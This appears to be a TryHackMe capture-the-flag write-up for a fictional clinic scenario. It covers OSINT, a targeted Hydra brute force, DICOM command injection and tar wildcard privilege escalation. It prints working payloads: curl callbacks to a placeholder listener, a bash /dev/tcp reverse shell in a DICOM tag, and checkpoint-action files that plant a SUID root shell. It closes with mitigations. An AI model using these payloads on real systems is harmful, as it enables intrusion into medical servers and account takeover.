# TryHackMe: SQ3 — Doctors Orders

**Category:** OSINT + Privilege Escalation
**Difficulty:** Medium
**Points:** 60

## TL;DR

Something's wrong with Dr. Will at the Cypher Creek Clinic, and Sheriff Hashley wants to know why. The trail starts on a fictional town's social web (a forum, a Strava-style activity tracker, a social network) and ends in a root shell on a medical imaging server. The path:

1. OSINT on a public forum (The Town Cryer) identifies a user stalking the clinic and reveals his password-reuse habit through his own posts.
2. That user's public writing is scraped into a wordlist, mangled with a "word + year" rule, and brute-forced against an internal social network (PeakBook).
3. The cracked account's inbox reveals a blackmail thread coercing a doctor into leaking his clinic's DICOM (medical imaging) configuration via a screenshot.
4. The leaked AE Title, host, and port are used to open an **unauthenticated DICOM association** with the real PACS server.
5. A crafted DICOM file triggers **OS command injection** through an unsanitized tag value, yielding a reverse shell as a low-privilege service account.
6. A root cron job running `tar` with a bare wildcard in an attacker-writable directory is abused via **tar wildcard/checkpoint injection** to drop a SUID root shell.

---

## 1. Initial Recon

A standard service scan only turned up two ports on the default top-1000:

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
8080/tcp open  http    Gunicorn
|_http-title: The CypherCreek Cyberspace
```

Note: a **full port sweep is required** to find the actual DICOM listener later in the chain —it does not appear in a default scan:

```bash
nmap -p- -sV <TARGET_IP>
```

```
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu
8080/tcp  open  http    Gunicorn
11112/tcp open  dicom?
```

Port `8080` serves **The CypherCreek Cyberspace** — an in-universe portal linking several sub-sites:

- `/towncryer/` — a public forum (profiles, posts, memberlist)
- `/peakbook/` — an internal, invite-only social network (login-walled)
- `/trekkie/` — a Strava-style activity tracker with public profiles and a town map
- `/handlehunter` — a cross-site username search tool
- `/guestbook`, `/library`, `/weather`, `/gazette` — flavor/red-herring pages

---

## 2. OSINT: Identifying the Attacker

The forum's public memberlist (`/towncryer/members`) exposes every user's avatar, join date, and post count. One entry stood out: an avatar filename that was a genuine upload hash rather than the stock `seed_<name>.png` template used by everyone else — a classic OSINT tell that someone uploaded a real photo.

That user, **`RidgeRunner_84`**, had a revealing profile:

- **Location:** "The quiet end of town"
- **Occupation:** "Independent contractor"
- **Interests:** "Long walks, local history, and other people's business"

His three forum posts, read together, form a confession:

1. A post about "Clinic Road" walking routes at night, describing watching the clinic's windows.
2. A reply in a password-manager thread admitting he reuses the same login everywhere and never writes it down.
3. A bakery-appreciation post mentioning he named an old cabin dog after his favorite dessert — **`cherrypie`**.

His **Trekkie** profile corroborated all of it: every logged activity was a tight loop around the clinic's **Medical Centre**, timestamped between 11PM and 4AM, with titles like *"Can't switch off"* and *"Couldn't sleep."* Pure motive confirmation — not a technical lead on its own.

A second forum member, **`F1r3wall_Phil`** (Occupation: Network Engineer), posted the actual *methodology* used against RidgeRunner_84 later in the chain: scraping a target's own public posts into a wordlist and running it against their login.

---

## 3. Building a Targeted Wordlist

Seed word scraped directly from the attacker's own posts: `cherrypie`.

A naive mangle (appending a two-digit number, a bare year) failed entirely. The working pattern, confirmed after exhausting the naive approach, was **word + full 4-digit year (1900–2026) + optional `!`**, generated with a hashcat rule:

```bash
echo "cherrypie" > rr_seed.txt

echo ":" > rr_full.rule
echo "c" >> rr_full.rule
for y in $(seq 1900 2026); do
  d1=${y:0:1}; d2=${y:1:1}; d3=${y:2:1}; d4=${y:3:1}
  echo "c \$${d1}\$${d2}\$${d3}\$${d4}"     >> rr_full.rule
  echo "c \$${d1}\$${d2}\$${d3}\$${d4}\$!"  >> rr_full.rule
done

hashcat --force -r rr_full.rule rr_seed.txt --stdout | sort -u > rr_mangled.txt
echo "RidgeRunner_84" > rr_user.txt
```

This produced 256 candidates — small enough for a fast, targeted Hydra run rather than a broad dictionary attack against every forum member.

---

## 4. Credential Stuffing Against PeakBook

PeakBook (`/peakbook/`) is a login-walled social network, explicitly excluded from the Handle Hunter search tool ("Private network – members only"), which ruled out any pre-auth enumeration path.

```bash
hydra -L rr_user.txt -P rr_mangled.txt <TARGET_IP> -s 8080 -f \
  http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password" -I
```

Result:

```
[8080][http-post-form] host: <TARGET_IP>   login: RidgeRunner_84   password: Cherrypie1991
```

**Key finding:** no account lockout, rate limiting, or CAPTCHA on the login form — the full 256-candidate run completed in well under a minute.

---

## 5. Pivoting Inside PeakBook

Logging in revealed the account's real display name: **"Ben Dit."** The inbox contained a single conversation with **Dr. Will Wellby**, the clinic's physician — a textbook blackmail thread:

> *"Evening, Doctor. Hope the clinic's keeping well. Be a terrible shame if those patient records I'm sitting on went for a little walk."*
>
> *"Go to the X-ray console in the imaging room. Open Configuration → DICOM → Destinations. There's an entry for the County PACS — that's the one that matters. Photograph the whole screen so I can read it clearly. Don't crop anything."*

The doctor complied and attached a full screenshot of the **RadiantView Modality Console v4.2**, disclosing:

| Field | Value |
|---|---|
| Called AE Title | `CCPACS7QK2XM4RT9` |
| Destination Host/IP | *(fictional, unroutable — in-universe flavor)* |
| Listening Port (real) | `11112` |
| Local/Calling AE Title | `HAYWRD_XR1` |
| Station Name | `XR-ROOM-1` |

**Note on reading the screenshot:** OCR (`tesseract`) caught characters that a manual read missed, and vice versa — cross-checking both the raw image and OCR output was necessary to get the 16-character AE title exactly right, since DICOM associations reject on any mismatch (`Called AE Title Not Recognized`).

---

## 6. DICOM Reconnaissance

With the correct AE title and the real listening port (`11112`, not the in-fiction port shown on the console):

```bash
echoscu -v -d -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 <TARGET_IP> 11112
```

```
I: Association Accepted (Max Send PDV: 16372)
I: Sending Echo Request (MsgID 1)
I: Received Echo Response (Success)
```

**Critical finding:** the PACS accepted an association from an arbitrary, unregistered Calling AE Title with no host or AE title allowlisting. No authentication of any kind was required to talk to the server.

---

## 7. Building a C-STORE Write Primitive

A first attempt using a JPEG-wrapped DICOM file was rejected (`unable to convert dataset from 'JPEG Baseline'...`). The fix was generating a proper uncompressed, Explicit-VR Little Endian file directly with `pydicom`:

```python
import pydicom
from pydicom.dataset import FileMetaDataset
from pydicom.uid import generate_uid, SecondaryCaptureImageStorage, ExplicitVRLittleEndian
import numpy as np

file_meta = FileMetaDataset()
file_meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
file_meta.MediaStorageSOPInstanceUID = generate_uid()
file_meta.TransferSyntaxUID = ExplicitVRLittleEndian

ds = pydicom.dataset.FileDataset("test.dcm", {}, file_meta=file_meta, preamble=b"\0"*128)
ds.Modality = "OT"
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.SOPInstanceUID = file_meta.MediaStorageSOPInstanceUID
ds.SOPClassUID = SecondaryCaptureImageStorage
ds.is_little_endian = True
ds.is_implicit_VR = False
ds.Rows, ds.Columns = 8, 8
ds.SamplesPerPixel = 1
ds.PhotometricInterpretation = "MONOCHROME2"
ds.BitsAllocated = 8
ds.BitsStored = 8
ds.HighBit = 7
ds.PixelRepresentation = 0
ds.PixelData = (np.zeros((8, 8), dtype=np.uint8)).tobytes()
ds.PatientName = "Test^Patient"
ds.PatientID = "TEST001"
ds.save_as("/tmp/test.dcm", write_like_original=False)
```

```bash
storescu -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 <TARGET_IP> 11112 /tmp/test.dcm
# 0x0000: Success
```

Confirmed: unauthenticated `C-STORE` was fully permitted — a reliable write primitive into the PACS.

---

## 8. Finding and Exploiting Command Injection

Rather than guess which DICOM tag might be unsafely processed, every commonly-handled text tag was tested systematically — one field per file, each carrying an out-of-band callback to an attacker-controlled HTTP listener:

```python
fields_to_test = [
    "PatientName", "PatientID", "StudyDescription", "SeriesDescription",
    "InstitutionName", "ReferringPhysicianName", "AccessionNumber",
    "StudyID", "OperatorsName", "PerformingPhysicianName",
]
# each ds.<field> = f"test; curl http://<LISTENER_IP>:8000/hit-{field} #"
```

```bash
for f in PatientName PatientID StudyDescription SeriesDescription InstitutionName \
         ReferringPhysicianName AccessionNumber StudyID OperatorsName PerformingPhysicianName; do
  storescu -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 <TARGET_IP> 11112 /tmp/test_${f}.dcm
done
```

With `python3 -m http.server 8000` listening:

```
GET /hit-InstitutionName HTTP/1.1
```

**`InstitutionName` was the vulnerable tag.** A custom Lua post-processing script on the server (`archive.lua`, discovered later from the shell) passes this value, unsanitized, into `os.execute()`.

**Confirming execution context:**

```python
ds.InstitutionName = f"x; curl http://<LISTENER_IP>:8000/out-$(whoami)-$(id -u) #"
```

```
GET /out-orthanc-116
```

Running as the `orthanc` service account, uid 116.

**Full reverse shell:**

```python
ds.InstitutionName = "x; bash -c 'bash -i >& /dev/tcp/<LISTENER_IP>/4445 0>&1' #"
```

```bash
nc -lvnp 4445   # in a separate terminal, started first
storescu -aec CCPACS7QK2XM4RT9 -aet HAYWRD_XR1 <TARGET_IP> 11112 /tmp/shell.dcm
```

```
connect to [<LISTENER_IP>] from (UNKNOWN) [<TARGET_IP>] 36394
orthanc@tryhackme-2404:/$ whoami
orthanc
orthanc@tryhackme-2404:/$ id
uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
```

**User flag** found at `/var/lib/orthanc/user.txt`.

---

## 9. Privilege Escalation: tar Wildcard Injection

Enumerating scheduled jobs:

```bash
cat /etc/cron.d/*
```

```
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

```bash
cat /opt/cypher-imaging/bin/backup-archive.sh
```

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The target directory, `/var/lib/orthanc/archive`, was fully writable by the low-privileged `orthanc` account, and the root-run script invokes `tar` with a bare, unquoted wildcard — the classic **tar wildcard injection** primitive. Dropping files named like `tar`'s own long options causes `tar` to interpret them as flags rather than filenames when the shell glob expands `*`.

```bash
cat > /var/lib/orthanc/archive/shell.sh << 'EOF'
#!/bin/bash
chmod +s /bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
chmod +x /var/lib/orthanc/archive/shell.sh

touch /var/lib/orthanc/archive/--checkpoint=1
touch "/var/lib/orthanc/archive/--checkpoint-action=exec=sh shell.sh"
```

On the next cron tick (within 5 minutes, on the system clock — not 5 minutes from when the files were planted):

```bash
ls -la /tmp/rootbash
# -rwsr-sr-x 1 root root 1446024 ... /tmp/rootbash
```

```bash
/tmp/rootbash -p
whoami   # root
cat /root/root.txt
```

**Root flag** captured.

---

## Attack Chain Summary

```
Public forum OSINT (The Town Cryer)
  └─ Password-reuse admission + personal detail ("cherrypie")
     └─ cewl/hashcat wordlist (word + year mangle)
        └─ Hydra brute force → PeakBook login
           └─ Blackmail DM thread with Dr. Will Wellby
              └─ Leaked DICOM config (AE title, port)
                 └─ Unauthenticated DICOM association (echoscu)
                    └─ Unauthenticated C-STORE write primitive
                       └─ OS command injection via InstitutionName tag
                          └─ Reverse shell as orthanc (uid 116) → user.txt
                             └─ Root cron + tar wildcard injection
                                └─ SUID root shell → root.txt
```

---

## Key Vulnerabilities

1. **Password reuse across public and internal accounts** — an OSINT-derived wordlist from a public persona directly cracked an internal login.
2. **Predictable password policy** — passwords followed a guessable "word + year(+!)" structure.
3. **No brute-force protection** on the PeakBook login form (no lockout, rate limiting, or CAPTCHA).
4. **Social engineering/coercion of staff** — a compromised social account was used to blackmail a physician into exfiltrating sensitive configuration data, bypassing all technical controls.
5. **Unauthenticated DICOM associations** — no AE title/host allowlisting; any device could connect and push data.
6. **OS command injection via untrusted DICOM tag data** — a custom Lua callback fed attacker-controlled DICOM header fields directly into `os.execute()`.
7. **Insecure root cron job** vulnerable to `tar` wildcard injection, in a directory writable by a low-privileged service account.

## Mitigations

- Eliminate password reuse; enforce strong, non-dictionary passwords; require a password manager.
- Add login-form hardening: lockout, exponential backoff, CAPTCHA, alerting on high-volume failed attempts.
- Train staff on social-engineering/coercion scenarios with a clear reporting channel.
- Restrict DICOM associations to known, trusted modalities (`DicomCheckModalityHost: true`, explicit `DicomModalities` allowlist, disable `DicomAlwaysAllowStore`).
- Enable DICOM TLS and mutual authentication instead of plaintext, unauthenticated associations.
- Never pass untrusted DICOM tag values into shell commands — sanitize/validate all tag data; avoid string-concatenated `os.execute()` calls in custom callbacks.
- Fix the backup script to avoid wildcard expansion (`tar -C <dir> -czf archive.tgz .` or `find ... -print0 | tar --null -T -`).
- Apply least privilege between the application account and root-scheduled automation — never let a service account write into a path that root-run automation later processes.

## Tools Used

`nmap`, `cewl`, `hashcat`, `hydra`, `curl`, `tesseract`, `dcmtk` (`echoscu`/`storescu`), `pydicom`, `netcat`, `tar` (GNU tar 1.35)

---

*Flags intentionally omitted from this writeup per TryHackMe's community guidelines on sharing room solutions.*
